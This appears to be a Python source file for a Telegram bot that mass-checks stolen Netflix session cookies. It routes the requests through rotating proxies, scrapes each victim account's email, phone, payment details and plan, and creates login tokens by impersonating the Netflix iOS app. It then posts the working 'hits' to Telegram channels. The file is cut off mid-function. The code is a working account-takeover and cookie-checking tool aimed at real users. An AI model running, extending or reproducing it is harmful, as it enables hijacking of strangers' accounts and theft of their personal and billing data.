import asyncio
import html
import json
import os
import queue
import random
import re
import threading
import time
import unicodedata
import uuid
import zipfile
from datetime import datetime, timedelta, timezone

import requests
from urllib3.exceptions import InsecureRequestWarning

try:
    from telethon import TelegramClient, events
    from telethon.sessions import StringSession
    TELETHON_AVAILABLE = True
except Exception:
    TELETHON_AVAILABLE = False

# ----------------------------------------------------------------------
# Writable storage paths (PermissionError resilient)
# ----------------------------------------------------------------------
def _resolve_data_dir():
    candidates = [
        (os.environ.get("BOT_DATA_DIR") or "").strip(),
        (os.environ.get("DATA_DIR") or "").strip(),
        os.path.join(os.getcwd(), "data"),
        "/tmp/netflix_bot_data",
    ]
    for candidate in candidates:
        if not candidate:
            continue
        try:
            os.makedirs(candidate, exist_ok=True)
            probe = os.path.join(candidate, f".write_test_{os.getpid()}")
            with open(probe, "w", encoding="utf-8") as f:
                f.write("ok")
            os.remove(probe)
            return candidate
        except Exception:
            continue
    return "/tmp"

DATA_DIR = _resolve_data_dir()
RESULTS_DIR = os.path.join(DATA_DIR, "Results")
WORK_DIR = os.path.join(DATA_DIR, "work")
COOKIES_DIR = os.path.join(DATA_DIR, "cookies")
FAILED_DIR = os.path.join(DATA_DIR, "failed")
BROKEN_DIR = os.path.join(DATA_DIR, "broken")
BOT_CACHE_FILE = os.path.join(RESULTS_DIR, "bot_hits_cache.json")
SEEN_MSG_FILE = os.path.join(RESULTS_DIR, "seen_source_messages.json")
PROXY_FILE = os.path.join(DATA_DIR, "proxy.txt")

DEFAULT_GROUP_CHAT_ID = -1005996223737

LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

BOT_CACHE = {}
BOT_CACHE_LOCK = threading.Lock()
FILE_IO_LOCK = threading.Lock()
SEEN_SOURCE_IDS = set()
FETCH_TRIGGER_EVENT = threading.Event()
BACKGROUND_STATUS = {"last_fetch": "Never", "last_error": "", "fetched_files": 0, "vault_uploads": 0, "last_cpm": 0}

# ----------------------------------------------------------------------
# Env helpers
# ----------------------------------------------------------------------
def get_group_chat_id():
    raw = (os.environ.get("GROUP_CHAT_ID") or "").strip()
    if not raw:
        return DEFAULT_GROUP_CHAT_ID
    try:
        return int(raw)
    except ValueError:
        return DEFAULT_GROUP_CHAT_ID

def get_admin_ids():
    raw = (os.environ.get("ADMIN_IDS") or "").strip()
    if not raw:
        return set()
    return {int(p.strip()) for p in re.split(r"[,\s;]+", raw) if p.strip().isdigit()}

def is_admin(user_id):
    admins = get_admin_ids()
    return True if not admins else (user_id in admins)

def get_render_threads():
    try:
        return max(4, min(32, int(os.environ.get("RENDER_THREADS", "12"))))
    except ValueError:
        return 12

# ----------------------------------------------------------------------
# Safe file helpers
# ----------------------------------------------------------------------
def safe_makedirs(path):
    if not path:
        return
    try:
        os.makedirs(path, exist_ok=True)
    except PermissionError:
        fallback = os.path.join("/tmp", os.path.basename(path.rstrip("/\\")) or "data")
        os.makedirs(fallback, exist_ok=True)

def safe_write_bytes(path, data):
    with FILE_IO_LOCK:
        parent = os.path.dirname(path) or DATA_DIR
        safe_makedirs(parent)
        tmp_path = os.path.join(parent, f".tmp_{uuid.uuid4().hex}.part")
        try:
            with open(tmp_path, "wb") as f:
                f.write(data)
                f.flush()
                try:
                    os.fsync(f.fileno())
                except OSError:
                    pass
            os.replace(tmp_path, path)
            return path
        except PermissionError:
            try:
                if os.path.exists(tmp_path):
                    os.remove(tmp_path)
            except Exception:
                pass
            fallback_path = os.path.join("/tmp", os.path.basename(path) or "output.bin")
            with open(fallback_path, "wb") as f:
                f.write(data)
            return fallback_path

def safe_remove(path):
    if not path:
        return
    try:
        if os.path.exists(path):
            os.remove(path)
    except Exception:
        pass

def create_base_folders():
    for folder in (DATA_DIR, RESULTS_DIR, WORK_DIR, COOKIES_DIR, FAILED_DIR, BROKEN_DIR):
        safe_makedirs(folder)
    if not os.path.exists(PROXY_FILE):
        try:
            safe_write_bytes(PROXY_FILE, b"# ip:port\n")
        except Exception:
            pass

# ----------------------------------------------------------------------
# Cookie & account parsing
# ----------------------------------------------------------------------
def _decode_unicode_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def _decode_hex_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for src, dst in (
        ("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "), ("&nbsp;", " "), ("u00A0", " "),
        ("\\/", "/"), ('\\"', '"'), ("\\n", " "), ("\\t", " "),
    ):
        cleaned = cleaned.replace(src, dst)
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_hex_escape, cleaned)
        cleaned = re.sub(r"(?<!\\)\bu([0-9a-fA-F]{4})(?![0-9a-fA-F])", _decode_unicode_escape, cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == prev:
            break
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def canonicalize_netflix_cookie_name(name):
    n = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(n.lower(), n)

def is_netflix_cookie_entry(domain, name):
    d = str(domain or "").lower()
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or "netflix." in d

def has_required_netflix_cookies(cookie_dict):
    if not isinstance(cookie_dict, dict):
        return False
    return all(decode_netflix_value(cookie_dict.get(k)) for k in LOGIN_REQUIRED_NETFLIX_COOKIES)

def split_netscape_cookie_columns(line):
    s = line.strip()
    if not s or (s.startswith("#") and not s.startswith("#HttpOnly_")):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []

def extract_netscape_cookie_entries(raw_text):
    entries = []
    for idx, line in enumerate(raw_text.splitlines()):
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7:
            continue
        if parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
            continue
        if not re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()):
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if is_netflix_cookie_entry(parts[0], name):
            entries.append({
                "domain": parts[0].replace("#HttpOnly_", "", 1),
                "tail_match": parts[1].upper(),
                "path": parts[2] or "/",
                "secure": parts[3].upper(),
                "expires": parts[4].strip() or "0",
                "name": name,
                "value": parts[6],
                "position": idx,
            })
    return entries

def extract_json_cookie_entries(content):
    try:
        data = json.loads(content)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") or data.get("items") or [data]
    if not isinstance(data, list):
        return []
    entries = []
    for idx, c in enumerate(data):
        if not isinstance(c, dict):
            continue
        name = canonicalize_netflix_cookie_name(c.get("name", ""))
        domain = str(c.get("domain", ""))
        if is_netflix_cookie_entry(domain, name):
            entries.append({
                "domain": domain,
                "tail_match": "TRUE" if domain.startswith(".") else "FALSE",
                "path": c.get("path", "/"),
                "secure": "TRUE" if c.get("secure", False) else "FALSE",
                "expires": str(c.get("expirationDate", c.get("expiration", 0))),
                "name": name,
                "value": str(c.get("value", "")),
                "position": idx,
            })
    return entries

def extract_raw_cookie_entries(raw_text):
    pattern = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.IGNORECASE,
    )
    entries = []
    for idx, m in enumerate(pattern.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(m.group("name"))
        val = m.group("value")
        if len(val) >= 2 and val[0] == val[-1] and val[0] in {"'", '"'}:
            val = val[1:-1]
        else:
            val = val.rstrip(",")
        entries.append({
            "domain": ".netflix.com", "tail_match": "TRUE", "path": "/",
            "secure": "TRUE" if name == "SecureNetflixId" else "FALSE",
            "expires": "0", "name": name, "value": val, "position": idx,
        })
    return entries

def cookies_dict_from_netscape(netscape_text):
    out = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if is_netflix_cookie_entry(parts[0], name):
                out[name] = parts[6]
    return out

def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for e in entries:
        if e.get("name"):
            by_name.setdefault(e["name"], []).append(e)
    if not by_name:
        return []
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for i in range(count):
        selected = []
        for items in by_name.values():
            if i < len(items):
                selected.append(items[i])
            elif len(items) == 1:
                selected.append(items[0])
        if not selected:
            continue
        selected.sort(key=lambda x: x.get("position", 0))
        txt = "\n".join(
            f"{e['domain']}\t{e['tail_match']}\t{e['path']}\t{e['secure']}\t{e['expires']}\t{e['name']}\t{e['value']}"
            for e in selected
        )
        bundles.append({"index": i + 1, "total": count, "netscape_text": txt, "cookies": cookies_dict_from_netscape(txt)})
    return bundles

def extract_netflix_cookie_bundles(content):
    for fn in (extract_json_cookie_entries, extract_netscape_cookie_entries, extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(fn(content))
        if bundles:
            return bundles
    return []

def extract_first_match(text, patterns, flags=0):
    for p in patterns:
        m = re.search(p, text, flags)
        if m:
            return decode_netflix_value(m.group(1))
    return None

def parse_boolean_value(val):
    if isinstance(val, bool):
        return val
    if isinstance(val, (int, float)):
        return bool(val) if val in (0, 1) else None
    cleaned = decode_netflix_value(val)
    if not cleaned:
        return None
    low = cleaned.strip().lower()
    return True if low in {"true", "yes", "1", "on"} else (False if low in {"false", "no", "0", "off"} else None)

def extract_profile_names(text):
    names = []
    for p in (r'"profileName"\s*:\s*"([^"]+)"', r'"name"\s*:\s*"([^"]+)"'):
        for found in re.findall(p, text):
            d = decode_netflix_value(found)
            if d and d not in names and len(d) <= 40:
                names.append(d)
    return ", ".join(names[:8]) if names else None

def extract_info(response_text):
    return {
        "accountOwnerName": extract_first_match(response_text, [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"']),
        "email": extract_first_match(response_text, [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"', r'"loginId"\s*:\s*"([^"]+)"']),
        "countryOfSignup": extract_first_match(response_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
        "memberSince": extract_first_match(response_text, [r'"memberSince"\s*:\s*"([^"]+)"']),
        "nextBillingDate": extract_first_match(response_text, [r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": extract_first_match(response_text, [r'"userGuid"\s*:\s*"([^"]+)"']),
        "membershipStatus": extract_first_match(response_text, [r'"membershipStatus"\s*:\s*"([^"]+)"']),
        "maxStreams": extract_first_match(response_text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": extract_first_match(response_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": extract_first_match(response_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"']),
        "paymentMethodType": extract_first_match(response_text, [r'"paymentMethodType"\s*:\s*"([^"]+)"', r'"paymentMethod"\s*:\s*"([^"]+)"']),
        "maskedCard": extract_first_match(response_text, [r'"maskedCard"\s*:\s*"([^"]+)"', r'"paymentMethodLast4"\s*:\s*"([^"]+)"']),
        "phoneNumber": extract_first_match(response_text, [r'"phoneNumber"\s*:\s*"([^"]+)"']),
        "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
        "holdStatus": "Yes" if parse_boolean_value(extract_first_match(response_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)'])) else "No",
        "emailVerified": "Yes" if parse_boolean_value(extract_first_match(response_text, [r'"emailVerified"\s*:\s*(true|false)'])) else "No",
        "profilesDisplay": extract_profile_names(response_text),
    }

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    s = "".join(ch for ch in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", s.lower(), flags=re.UNICODE).strip("_") or "unknown"

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value((info or {}).get("localizedPlanName"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan) if raw_plan else ""
    if "premium" in norm or "4k" in norm or "uhd" in norm:
        return "premium", "Premium"
    if "standard" in norm and "ad" in norm:
        return "standard_with_ads", "Standard With Ads"
    if "standard" in norm:
        return "standard", "Standard"
    if "basic" in norm:
        return "basic", "Basic"
    if "mobile" in norm:
        return "mobile", "Mobile"
    return (norm or "unknown"), (raw_plan or "Unknown")

def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member"

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned[:19], fmt[:19])
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        return None

def is_active_subscription(info):
    next_billing = (info or {}).get("nextBillingDate")
    if not next_billing:
        return False
    parsed = parse_localized_date(next_billing)
    return parsed.date() > datetime.now().date() if parsed else False

def get_nftoken_expiry_utc(expires=None):
    if isinstance(expires, (int, float)):
        ts = int(expires)
        if len(str(abs(ts))) == 13:
            ts //= 1000
        return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value((cookie_dict or {}).get("NetflixId"))
    if not netflix_id:
        return None, "Missing NetflixId"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    for _ in range(max(1, int(attempts or 1))):
        try:
            resp = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if resp.status_code != 200:
                continue
            data = resp.json()
            token_data = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}, None
        except Exception:
            continue
    return None, "NFToken API error"

def load_proxies():
    proxies = []
    if not os.path.exists(PROXY_FILE):
        return proxies
    try:
        with open(PROXY_FILE, "r", encoding="utf-8") as f:
            for line in f:
                s = line.strip()
                if not s or s.startswith("#"):
                    continue
                if "://" not in s and re.match(r"^[^:\s]+:\d+$", s):
                    s = f"http://{s}"
                proxies.append({"http": s, "https": s})
    except Exception:
        pass
    return proxies

def get_account_page(session, proxy=None, request_timeout=15):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    resp = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if resp.status_code == 200 and resp.text:
        return resp.text, resp.status_code, extract_info(resp.text)
    return resp.text, resp.status_code, None

def get_cookie_tasks_from_source(source_path):
    tasks = []
    if os.path.isfile(source_path):
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                bundles = extract_netflix_cookie_bundles(f.read())
            for b in bundles:
                tasks.append({"kind": "bundle", "cookie_file": os.path.basename(source_path), "bundle": b})
        except Exception:
            pass
    elif os.path.isdir(source_path):
        for root, _, files in os.walk(source_path):
            for fname in sorted(files):
                if not fname.lower().endswith((".txt", ".json")):
                    continue
                path = os.path.join(root, fname)
                try:
                    with open(path, "r", encoding="utf-8", errors="ignore") as f:
                        bundles = extract_netflix_cookie_bundles(f.read())
                    for b in bundles:
                        tasks.append({"kind": "bundle", "cookie_file": fname, "bundle": b})
                except Exception:
                    continue
    return tasks

# ----------------------------------------------------------------------
# Persistent cache + fallback disk sync
# ----------------------------------------------------------------------
def load_bot_cache():
    global BOT_CACHE
    loaded = {}
    try:
        if os.path.exists(BOT_CACHE_FILE):
            with open(BOT_CACHE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, dict):
                loaded.update(data)
    except Exception:
        pass
    with BOT_CACHE_LOCK:
        BOT_CACHE = loaded
    if not loaded:
        sync_hits_from_results_dir()

def sync_hits_from_results_dir():
    if not os.path.exists(RESULTS_DIR):
        return 0
    added = 0
    for root, _, files in os.walk(RESULTS_DIR):
        for fname in sorted(files):
            if fname in (os.path.basename(BOT_CACHE_FILE), os.path.basename(SEEN_MSG_FILE)):
                continue
            fpath = os.path.join(root, fname)
            if fname.lower().endswith(".json"):
                try:
                    with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                        data = json.load(f)
                    if isinstance(data, dict):
                        for k, v in data.items():
                            if isinstance(v, dict) and v.get("info"):
                                hid = v.get("id") or str(k)
                                with BOT_CACHE_LOCK:
                                    if hid not in BOT_CACHE:
                                        BOT_CACHE[hid] = {**v, "id": hid}
                                        added += 1
                except Exception:
                    continue
    if added:
        save_bot_cache()
    return added

def save_bot_cache():
    with BOT_CACHE_LOCK:
        payload = json.dumps(BOT_CACHE, ensure_ascii=False).encode("utf-8")
    try:
        safe_write_bytes(BOT_CACHE_FILE, payload)
    except Exception:
        pass

def clear_old_bot_cache():
    with BOT_CACHE_LOCK:
        BOT_CACHE.clear()
    safe_remove(BOT_CACHE_FILE)

def load_seen_source_ids():
    global SEEN_SOURCE_IDS
    try:
        if os.path.exists(SEEN_MSG_FILE):
            with open(SEEN_MSG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, list):
                SEEN_SOURCE_IDS = {int(x) for x in data if str(x).isdigit()}
    except Exception:
        SEEN_SOURCE_IDS = set()

def save_seen_source_ids():
    payload = json.dumps(sorted(SEEN_SOURCE_IDS)).encode("utf-8")
    try:
        safe_write_bytes(SEEN_MSG_FILE, payload)
    except Exception:
        pass

# ----------------------------------------------------------------------
# Telegram Bot API helpers + Group Chat mirror (-1005996223737)
# ----------------------------------------------------------------------
def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def _mask_email(email_str):
    raw = (email_str or "").strip()
    if "@" not in raw:
        return "hidden"
    local, domain = raw.split("@", 1)
    prefix = local[:2] if len(local) >= 2 else local[:1]
    return f"{prefix}***@{domain}"

def tg_api(token, method, payload=None, files=None, timeout=35):
    url = f"https://api.telegram.org/bot{token}/{method}"
    try:
        if files:
            r = requests.post(url, data=payload or {}, files=files, timeout=timeout)
        else:
            r = requests.post(url, json=payload or {}, timeout=timeout)
        return r.json()
    except Exception:
        return {"ok": False}

def tg_send_group(token, text, reply_markup=None):
    gid = get_group_chat_id()
    if not gid:
        return
    payload = {
        "chat_id": gid,
        "text": text[:4000],
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    tg_api(token, "sendMessage", payload)

def tg_edit_message(token, chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    tg_api(token, "editMessageText", payload)

# ----------------------------------------------------------------------
# Randomized Single-by-Single CPM Thread Checker
# ----------------------------------------------------------------------
def run_cookie_check_single_by_single(cookie_source, num_threads=None, progress_cb=None, on_hit_cb=None):
    create_base_folders()
    threads_count = num_threads or get_render_threads()
    tasks = get_cookie_tasks_from_source(cookie_source)
    total = len(tasks)
    if total == 0:
        return {
            "total": 0,
            "hits": [],
            "cpm": 0,
            "counts": {"hits": 0, "skipped_free": 0, "skipped_expired": 0, "skipped_dup": 0, "bad": 0, "errors": 0},
        }

    # Shuffle tasks so background checking runs randomly single-by-single
    random.shuffle(tasks)
    single_queue = queue.Queue()
    for t in tasks:
        single_queue.put(t)

    counts = {"hits": 0, "skipped_free": 0, "skipped_expired": 0, "skipped_dup": 0, "bad": 0, "errors": 0}
    done_count = [0]
    seen_emails = set()
    seen_lock = threading.Lock()
    stats_lock = threading.Lock()
    stop_event = threading.Event()
    start_time = time.time()
    new_hits = []
    proxies = load_proxies()
    retryable_codes = {403, 429, 500, 502, 503, 504}

    def pick_random_proxy(used):
        if not proxies:
            return None, None
        avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(avail)
        return proxies[idx], idx

    def calc_cpm():
        elapsed = max(0.001, time.time() - start_time)
        return int((done_count[0] / elapsed) * 60) if done_count[0] > 0 else 0

    def single_worker():
        while not stop_event.is_set():
            try:
                task = single_queue.get_nowait()
            except queue.Empty:
                break
            time.sleep(random.uniform(0.08, 0.35))
            bundle = task.get("bundle") or {}
            netscape_content = bundle.get("netscape_text", "")
            cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
            if not cookies or not has_required_netflix_cookies(cookies):
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1
                    cpm = calc_cpm()
                if progress_cb:
                    progress_cb(done_count[0], total, cpm, dict(counts), task.get("cookie_file", ""))
                continue

            session = requests.Session()
            session.cookies.update(cookies)
            used_proxies = set()
            response_text = None
            status_code = None
            extracted_info = None
            last_exc = None

            for attempt in range(3):
                proxy, p_idx = pick_random_proxy(used_proxies)
                if p_idx is not None:
                    used_proxies.add(p_idx)
                try:
                    response_text, status_code, extracted_info = get_account_page(session, proxy, request_timeout=15)
                    if status_code == 200 and response_text:
                        break
                    if status_code in retryable_codes and attempt < 2:
                        time.sleep(random.uniform(0.2, 0.7))
                        continue
                    break
                except Exception as exc:
                    last_exc = exc

            hit_record = None
            if status_code == 200 and response_text:
                info = extracted_info or extract_info(response_text)
                email_key = (decode_netflix_value(info.get("email")) or "").strip().lower()
                if not is_subscribed_account(info):
                    with stats_lock:
                        counts["skipped_free"] += 1
                        done_count[0] += 1
                elif not is_active_subscription(info):
                    with stats_lock:
                        counts["skipped_expired"] += 1
                        done_count[0] += 1
                else:
                    dup = False
                    if email_key:
                        with seen_lock:
                            if email_key in seen_emails:
                                dup = True
                            else:
                                seen_emails.add(email_key)
                    if dup:
                        with stats_lock:
                            counts["skipped_dup"] += 1
                            done_count[0] += 1
                    else:
                        nft_data, _ = create_nftoken(cookies, 1)
                        hit_id = uuid.uuid4().hex[:10]
                        hit_record = {
                            "id": hit_id,
                            "info": info,
                            "cookie": netscape_content,
                            "nftoken": nft_data,
                            "created_at": datetime.now(timezone.utc).isoformat(),
                        }
                        with BOT_CACHE_LOCK:
                            BOT_CACHE[hit_id] = hit_record
                        save_bot_cache()
                        with stats_lock:
                            counts["hits"] += 1
                            new_hits.append(hit_record)
                            done_count[0] += 1
            elif last_exc is not None or status_code in retryable_codes:
                with stats_lock:
                    counts["errors"] += 1
                    done_count[0] += 1
            else:
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1

            with stats_lock:
                cpm = calc_cpm()
                BACKGROUND_STATUS["last_cpm"] = cpm
                snap_counts = dict(counts)
                snap_done = done_count[0]

            if hit_record and on_hit_cb:
                try:
                    on_hit_cb(hit_record)
                except Exception:
                    pass
            if progress_cb:
                progress_cb(snap_done, total, cpm, snap_counts, task.get("cookie_file", ""))

    workers = [threading.Thread(target=single_worker, daemon=True) for _ in range(threads_count)]
    for w in workers:
        w.start()
    for w in workers:
        w.join()

    stop_event.set()
    save_bot_cache()
    final_cpm = calc_cpm()
    BACKGROUND_STATUS["last_cpm"] = final_cpm
    return {"total": total, "hits": new_hits, "cpm": final_cpm, "counts": counts}

# ----------------------------------------------------------------------
# Background Telethon fetcher (NO cookie forwarding to channels)
# ----------------------------------------------------------------------
def _normalize_channel_ref(raw_val, default_username):
    val = (raw_val or default_username).strip()
    val = re.sub(r"^https?://t\.me/", "", val, flags=re.IGNORECASE).strip("/")
    return val

async def _publish_hit_summary_only(client, target_channel, group_chat_id, source_name, result, bot_token):
    """Publishes hit metadata only (no forwarded messages, no raw cookies)."""
    hits = result.get("hits") or []
    counts = result.get("counts") or {}
    if not hits:
        return 0
    lines = []
    for i, item in enumerate(hits, start=1):
        info = item.get("info") or {}
        _, plan_label = derive_plan_info(info, True)
        masked = _mask_email(info.get("email"))
        country = info.get("countryOfSignup") or "??"
        quality = info.get("videoQuality") or "N/A"
        lines.append(f"{i}. {country} | {plan_label} | {quality} | {masked}")
    summary = (
        f"<b>✅ Vault Hits Summary ({html.escape(source_name)})</b>\n"
        f"Active Hits: <code>{len(hits)}</code> | CPM: <code>{result.get('cpm', 0)}</code>\n"
        f"Skipped Free/Exp/Dup: <code>{counts.get('skipped_free',0)}/{counts.get('skipped_expired',0)}/{counts.get('skipped_dup',0)}</code>\n\n"
        + "\n".join(lines[:25])
    )
    await client.send_message(target_channel, summary[:4000], parse_mode="html")
    if bot_token and group_chat_id:
        tg_send_group(bot_token, summary)
    return 1

async def _telethon_background_loop(bot_token):
    api_id_raw = (os.environ.get("TG_API_ID") or "").strip()
    api_hash = (os.environ.get("TG_API_HASH") or "").strip()
    if not TELETHON_AVAILABLE or not api_id_raw.isdigit() or not api_hash:
